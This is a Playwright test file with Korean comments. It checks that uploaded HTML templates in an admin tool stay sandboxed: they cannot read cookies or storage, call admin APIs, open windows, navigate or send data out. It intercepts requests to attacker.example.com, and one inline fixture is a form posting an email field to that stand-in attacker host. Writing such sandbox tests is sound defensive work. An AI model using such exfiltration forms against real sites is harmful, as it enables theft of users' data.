import { expect, type FrameLocator, type Page, test } from "@playwright/test";
import { loginAsAdmin } from "./admin";

const ATTEMPTS = ["쿠키", "브라우저 저장소", "관리자 화면 읽기", "관리자 API", "관리자 API 변경", "외부 전송", "새 창", "관리자 화면 이동"];

/** 외부로 나간 요청과 로그아웃 요청을 기록 */
async function watch(page: Page) {
  const leaked: string[] = [];
  await page.context().route(/attacker\.example\.com|\/api\/admin\/auth\/logout/, (route) => {
    leaked.push(route.request().url());
    return route.abort();
  });
  page.context().on("page", (popup) => leaked.push(`새 창 ${popup.url()}`));
  return leaked;
}

async function expectBlocked(result: FrameLocator | Page) {
  await expect(result.locator("#result li")).toHaveText([...ATTEMPTS, "완료"].map((name) => `${name}: 막힘`));
}

test.beforeEach(({ page }) => loginAsAdmin(page));

test("악성 HTML은 등록 전후의 미리보기와 크게 보기에서 모두 격리됨", async ({ page }) => {
  test.setTimeout(60_000);
  const leaked = await watch(page);
  const preview = page.frameLocator('iframe[title="신청 폼 미리보기"]');

  await page.goto("/admin/templates/new");
  await page.locator("#html-file").setInputFiles("fixtures/malicious.html");
  await expectBlocked(preview);
  await page.waitForTimeout(2500);
  expect(leaked).toEqual([]);

  await page.getByRole("button", { name: "등록", exact: true }).click();
  await expect(page).toHaveURL(/\/admin\/templates\/\d+$/);
  await expectBlocked(preview);
  await page.waitForTimeout(2500);
  expect(leaked).toEqual([]);
  await expect(page).toHaveURL(/\/admin\/templates\/\d+$/);

  await page.getByRole("button", { name: "크게 보기" }).click();
  await expectBlocked(page.frameLocator('iframe[title="신청 폼 크게 보기"]'));
  await page.waitForTimeout(2500);
  expect(leaked).toEqual([]);

  // 미리보기 주소를 직접 열어도 격리되고, 관리자 로그인은 유지됨
  // 폼 전송이 막히면 load를 기다리는 goto가 끝나지 않아 응답까지만 대기
  const template = new URL(page.url()).pathname.split("/").at(-1);
  await page.goto(`/api${new URL(page.url()).pathname}/preview`, { waitUntil: "commit" });
  await expectBlocked(page);
  await page.goto(`${page.url()}?form=true`, { waitUntil: "commit" });
  await expectBlocked(page);

  // 캠페인 설정을 전달하는 미리보기도 같은 격리
  await page.goto(`/admin/campaigns/new?template=${template}`);
  await page.getByLabel("캠페인 이름").fill("TEST_악성 HTML");
  await page.getByRole("button", { name: "만들기", exact: true }).click();
  await expect(page.getByRole("button", { name: "공개하기" })).toBeVisible();
  await expectBlocked(preview);
  await page.waitForTimeout(2500);
  await expect(page).toHaveURL(/\/admin\/campaigns\/\d+\/form$/);
  await page.goto("/admin/campaigns");
  await expect(page.getByRole("button", { name: "로그아웃" })).toBeVisible();
  expect(leaked).toEqual([]);
});

test("미리보기에서 신청 버튼을 눌러도 화면이 그대로 유지됨", async ({ page }) => {
  await page.goto("/admin/templates/new");
  await page.locator("#html-file").setInputFiles({
    name: "external-action.html",
    mimeType: "text/html",
    buffer: Buffer.from(`<form action="https://attacker.example.com/form" method="post">
      <input name="email" type="email" value="test@example.com"><button>신청</button></form>`),
  });
  const button = page.frameLocator('iframe[title="신청 폼 미리보기"]').getByRole("button", { name: "신청" });
  await button.click();
  await page.waitForTimeout(1000);
  await expect(button).toBeVisible();
});
